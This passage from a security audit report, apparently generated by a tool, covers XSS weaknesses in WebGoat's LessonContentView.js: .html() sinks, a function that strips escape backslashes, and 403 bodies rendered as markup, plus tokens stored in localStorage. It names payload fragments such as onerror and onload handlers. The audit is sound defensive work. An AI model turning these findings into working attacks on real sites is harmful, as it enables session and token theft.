- **Explanation**: Both the access token and, more importantly, the long-lived refresh token are stored in `localStorage`, which is accessible to any JavaScript running in the page's origin. Any injected script (e.g., via a stored XSS in the application) can exfiltrate both tokens and reuse them to impersonate the user until the refresh token expires. Storing tokens in memory or `sessionStorage`, and using short-lived access tokens with `HttpOnly`, `Secure` cookie-based refresh tokens, reduces this exposure.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS – unsanitized server output rendered via jQuery `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:173 (also 180, 47)
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The AJAX response fields `feedback` and `output` (lines 120–121) come from the lesson endpoint the user just submitted and frequently contain attacker-controlled data (e.g., values the user typed that are echoed back by the lesson logic, or output of injected payloads such as SQLi/SSO results). They are inserted with `.html()`, so any embedded `<script>`, `<img onerror=...>` or `<svg onload=...>` executes in the page origin. Since this code runs inside the authenticated WebGoat session, a stored/reflected payload (or a malicious lesson author) can steal the session cookie, perform actions as the victim, or persist XSS across lesson pages. The `render()` path (`this.$el.find('.lesson-content').html(this.model.get('content'))`, line 47) sinks server-provided lesson content the same way.

### [MEDIUM] Active stripping of escape sequences defeats server-side output encoding
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:164-169
- **CWE**: CWE-79
- **Evidence**:
```
removeSlashesFromJSON: function (str) {
    // slashes are leftover escapes from JSON serialization by server
    // for every two char sequence starting with backslash,
    // replace them in the text with second char only
    return str.replace(/\\(.)/g, "$1");
},
```
- **Explanation**: This function removes every backslash from the response before rendering. If the server (or a security filter) outputs escaped characters such as `\<`, `\"`, or `\u003c` to neutralize markup, this code actively un-escapes them, re-activating HTML/JS that was previously inert. It converts an otherwise safely-encoded server response into an exploitable XSS payload that is then passed to the `.html()` sinks above. This is not correct JSON un-escaping (a proper `JSON.parse` should be used instead), it is a blanket character-deletion that guarantees bypass of any backslash-based encoding scheme.

### [MEDIUM] XSS via raw error response body rendered as HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:156-158
- **CWE**: CWE-79
- **Evidence**:
```
if (data.status == 403) {
    this.renderFeedback(data.responseText);
}
```
- **Explanation**: On a 403 response the raw HTTP response body is passed to `renderFeedback()`, which injects it into the DOM via `.html()`. Error pages/bodies are commonly influenced by attacker-controlled request data (paths, parameters reflected in error messages) or by intermediate proxies; a crafted request that triggers a 403 with reflected content results in script execution in the authenticated user's session. It also flows through `removeSlashesFromJSON()` (see above), so even backslash-escaped error output is un-escaped before injection.
